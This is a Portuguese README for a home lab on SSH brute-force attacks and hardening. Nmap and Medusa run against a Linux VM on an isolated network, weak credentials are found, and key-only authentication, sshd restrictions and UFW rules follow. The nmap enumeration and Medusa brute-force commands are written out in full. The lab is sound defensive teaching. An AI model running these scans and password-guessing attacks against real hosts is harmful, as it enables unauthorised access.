[English](./README.md) | **Português**

# 🛡️ Laboratório de Hardening SSH e Ataques de Força Bruta

> Um laboratório prático de segurança Linux, com foco em ataques controlados de autenticação SSH e na implementação de medidas defensivas para reduzir a superfície de ataque.

## 🗂️ Visão Geral

Este laboratório explora a segurança de um serviço SSH em um ambiente Linux isolado, simulando tentativas de acesso não autorizado por meio de um ataque de força bruta (brute force).

Com base nos resultados obtidos, diversas medidas de hardening foram implementadas para fortalecer a autenticação SSH, restringir o acesso à rede e reduzir a exposição do serviço.

O projeto aborda duas perspectivas complementares de segurança:

* **Segurança Ofensiva:** reconhecimento, enumeração de serviços e testes controlados de credenciais.
* **Segurança Defensiva:** autenticação por chave pública, restrições de acesso e configuração de firewall.

## 🎯 Objetivos

* Compreender como o serviço SSH funciona e como seus mecanismos de autenticação operam.
* Identificar serviços expostos e portas abertas em uma máquina Linux.
* Realizar testes controlados de força bruta utilizando listas de palavras (wordlists).
* Identificar credenciais fracas e configurações inseguras.
* Implementar autenticação SSH baseada em chaves.
* Aplicar medidas de hardening no servidor SSH.
* Configurar regras de firewall utilizando o UFW.
* Comparar o comportamento do ambiente antes e depois da implementação dos controles de segurança.

## ⚙️ Ambiente do Laboratório

| Componente | Configuração |
|---|---|
| Virtualização | Oracle VirtualBox |
| Rede | Adaptador Host-Only |
| Máquina Alvo | Arch Linux |
| Máquina Atacante | Kali Linux |
| Serviço SSH | OpenSSH |
| Varredura de Rede | Nmap |
| Testes de Força Bruta | Medusa |
| Firewall | UFW |
| Algoritmo de Chave SSH | Ed25519 |

### Configuração de Rede:

* IP inicial do alvo: 192.168.56.103
* IP do alvo após reinicialização: 192.168.56.104
* Rede Host-Only: 192.168.56.0/24
* Porta SSH padrão: 22
* Porta SSH após hardening: 24022

## 🪴 Preparação do Ambiente

O ambiente foi preparado na máquina alvo (Arch Linux).

### 1. Criação de Usuário

Uma conta de usuário dedicada foi criada para os testes de autenticação:

```bash
sudo useradd ssh_audit -c "SSH Audit Test" -s /bin/bash
sudo passwd ssh_audit
```

> Senha inicial do laboratório: `qwerty`.

A conta foi verificada nos arquivos /etc/passwd e /etc/group, confirmando que não era membro do grupo wheel.

### 2. Diretório de Auditoria

Um diretório dedicado foi criado para armazenar dados relacionados à auditoria:

```bash
sudo mkdir -p /opt/audit_data
sudo chown -R ssh_audit:ssh_audit /opt/audit_data
sudo chmod 750 /opt/audit_data
```

As permissões do diretório foram verificadas utilizando:

```bash
ls -ld /opt/audit_data
```

### 3. Verificação do Serviço SSH

O serviço SSH já estava instalado no sistema.

```bash
sudo systemctl status sshd
```

Um teste inicial de conexão foi realizado a partir da máquina atacante:

```bash
ssh ssh_audit@192.168.56.103
```

A autenticação foi realizada com sucesso utilizando a senha fraca configurada.

![Criação de alguns arquivos fictícios apenas para o laboratório](./images/ssh_audit-access-test.png)

## 🔍 Metodologia de Ataque

Todas as atividades ofensivas foram realizadas a partir da máquina Kali Linux, exclusivamente contra a máquina virtual pertencente a este laboratório.

### 1. Descoberta de Serviços

A porta SSH e a versão do serviço foram identificadas utilizando:

```bash
nmap -sV -p 22 192.168.56.103
```

A varredura identificou:
* Porta: 22
* Estado: aberta
* Serviço: ssh
* Versão do serviço.

### 2. Enumeração SSH

Os métodos de autenticação disponíveis e as chaves públicas do servidor foram investigados utilizando:

```bash
nmap -p 22 --script ssh-auth-methods,ssh-hostkey 192.168.56.103 | tee ssh_info.txt
```

### 3. Criação de Wordlists

Uma pequena lista de nomes de usuários foi criada:

```bash
echo -e "admin\nroot\nssh\nssh_audit\nsuport\nuser" > users.txt
```

Uma lista de senhas também foi criada para os testes:

```bash
echo -e "admin\nqwerty\n123456\nWelcome123\npassword" > pass.txt
```

### 4. Simulação de Ataque de Força Bruta

O Medusa foi utilizado para testar combinações de nomes de usuários e senhas:

```bash
medusa -h 192.168.56.103 -U users.txt -P pass.txt -M ssh | tee ssh_attack.txt
```

As tentativas de autenticação bem-sucedidas foram identificadas utilizando:

```bash
grep "SUCCESS" ssh_attack.txt
```

* Credenciais identificadas com sucesso:
    * `root` / `admin`
    * `ssh_audit` / `qwerty`

```bash
2026-12-04 16:41:31 ACCOUNT FOUND: [ssh] Host: 192.168.56.103 User: root Password: admin [SUCCESS]

2026-12-04 16:41:48 ACCOUNT FOUND: [ssh] Host: 192.168.56.103 User: ssh_audit Password: qwerty [SUCCESS]
```

![](./images/ssh-attack-result.png)

Os resultados demonstraram que credenciais previsíveis permitiram a autenticação bem-sucedida no serviço SSH, expondo uma configuração insegura e vulnerável a ataques de adivinhação de senhas.

## 🛡️ Configuração de Hardening SSH

Após identificar as credenciais fracas, foram implementados controles de segurança na máquina alvo.

### 1. Geração de Chaves SSH

Um par de chaves SSH foi gerado utilizando o algoritmo Ed25519:

```bash
ssh-keygen -t ed25519 -C "Hardening SSH"
```

A chave pública foi transferida para o servidor utilizando:

```bash
ssh-copy-id ssh_audit@192.168.56.103
```

Em seguida, foi realizado um teste de autenticação:

```bash
ssh ssh_audit@192.168.56.103
```

A conexão foi estabelecida com sucesso utilizando autenticação por chave SSH, sem a necessidade de informar a senha da conta.

### 2. Configuração SSH

Um arquivo de configuração dedicado foi criado para as configurações de hardening em: `/etc/ssh/sshd_config.d/01-hardening.conf`

As principais configurações aplicadas foram:

```bash
Port 24022
PermitRootLogin no
MaxAuthTries 3
PasswordAuthentication no
PubkeyAuthentication yes
KbdInteractiveAuthentication no
```

A finalidade de cada diretiva está descrita abaixo:

| Diretiva | Finalidade de Segurança |
| - | - |
| `Port 24022` | Altera a porta padrão de escuta do SSH |
| `PermitRootLogin no` | Impede o login remoto direto como root |
| `MaxAuthTries 3` | Limita as tentativas de autenticação por conexão |
| `PasswordAuthentication no` | Desativa a autenticação baseada em senha |
| `PubkeyAuthentication yes` | Habilita a autenticação por chave pública |
| `KbdInteractiveAuthentication no` | Desativa a autenticação interativa por teclado |

Antes de aplicar a configuração, o arquivo principal de configuração do SSH foi verificado para garantir que o diretório sshd_config.d estivesse incluído.

A sintaxe da configuração foi validada antes da reinicialização do serviço:

```bash
sudo sshd -t && sudo systemctl restart sshd
```

## 🧱 Configuração do Firewall

O UFW (Uncomplicated Firewall) foi utilizado para controlar o tráfego de entrada e saída na máquina alvo.

### 1. Instalação

```bash
sudo pacman -S ufw
```

### 2. Políticas Padrão

Bloquear conexões de entrada:

```bash
sudo ufw default deny incoming
```

Permitir conexões de saída:

```bash
sudo ufw default allow outgoing
```

### 3. Restrição de Acesso SSH

Uma regra de firewall foi criada para permitir conexões TCP na porta 24022 exclusivamente a partir da sub-rede interna do laboratório:

```bash
sudo ufw allow from 192.168.56.0/24 to any port 24022 proto tcp
```

Essa configuração restringe o acesso SSH aos dispositivos pertencentes à faixa de rede designada para acesso administrativo no laboratório.

### 4. Ativação do Firewall

```bash
sudo systemctl enable --now ufw
sudo ufw enable
```

As regras aplicadas foram verificadas utilizando:

```bash
sudo ufw status verbose
```

![](./images/firewall-status.png)

## 🔬 Validação e Resultados

Após implementar as medidas de hardening, testes adicionais foram realizados para avaliar o comportamento do ambiente.

### 1. Verificação do Endereço de Rede

Após uma reinicialização, a máquina alvo recebeu um novo endereço IP por meio do DHCP: `192.168.56.104`

Como a regra do UFW se aplica a toda a sub-rede 192.168.56.0/24, a alteração do endereço IP não exigiu nenhuma atualização nas regras do firewall.

### 2. Teste de Força Bruta - Porta SSH Padrão

O teste foi repetido contra a porta SSH padrão:

```bash
medusa -h 192.168.56.104 -U users.txt -P pass.txt -M ssh | tee ssh_attack_after_22.txt
```

![](./images/ssh-attack-result-after-22.png)

### 3. Teste de Força Bruta — Porta SSH Personalizada

Um segundo teste foi realizado contra a porta personalizada configurada durante o processo de hardening:

```bash
medusa -h 192.168.56.104 -n 24022 -U users.txt -P pass.txt -M ssh | tee ssh_attack_after_24022.txt
```

![](./images/ssh-attack-result-after-24022.png)

Esses testes permitiram analisar a diferença entre a exposição do serviço na porta padrão e seu comportamento após a implementação das novas configurações de segurança.

A ausência de tentativas de autenticação bem-sucedidas deve ser avaliada em conjunto com as evidências das configurações do firewall e do SSH. Alterar apenas a porta SSH não oferece proteção efetiva contra ataques de força bruta.

## 🍃 Antes vs. Depois do Hardening

A comparação abaixo resume as alterações de segurança implementadas ao longo do laboratório.

| Aspecto de Segurança | Antes | Depois |
| - | - | - |
| Porta SSH | 22 | 24022 |
| Login como Root | Permitido | Desativado |
| Autenticação por Senha | Habilitada | Desativada |
| Autenticação por Chave Pública | Não configurada para a conta de teste | Habilitada |
| Tentativas de Autenticação | Configuração padrão | Máximo de 3 por conexão |
| Conexões de Entrada | Comportamento padrão do firewall | Bloqueadas por padrão |
| Acesso SSH pela Rede | Disponível na configuração original | Restrito à rede 192.168.56.0/24 |

## 📖 Aprendizados

Ao longo deste laboratório, diversos conceitos importantes de administração Linux e cibersegurança foram explorados:

* **Segurança SSH:** mecanismos de autenticação, chaves públicas e configuração de acesso remoto.
* **Reconhecimento de Rede:** identificação de portas, serviços e métodos de autenticação utilizando o Nmap.
* **Análise de Força Bruta:** identificação de credenciais fracas por meio de testes controlados com o Medusa.
* **Administração Linux:** gerenciamento de usuários, grupos, permissões e serviços do sistema.
* **Hardening de Segurança:** redução da superfície de ataque por meio de configurações mais restritivas.
* **Gerenciamento de Firewall:** aplicação de políticas de tráfego e restrições de acesso baseadas em sub-redes.
* **Validação de Segurança:** comparação do comportamento do sistema antes e depois da implementação dos controles defensivos.

## ⚠️ Escopo e Aviso Legal

Este laboratório foi desenvolvido exclusivamente para fins educacionais, em um ambiente virtual isolado e sob meu controle.

As técnicas de reconhecimento e força bruta foram executadas exclusivamente contra máquinas virtuais pertencentes a este laboratório.

Todas as credenciais e wordlists utilizadas são fictícias e destinadas exclusivamente a fins de teste.
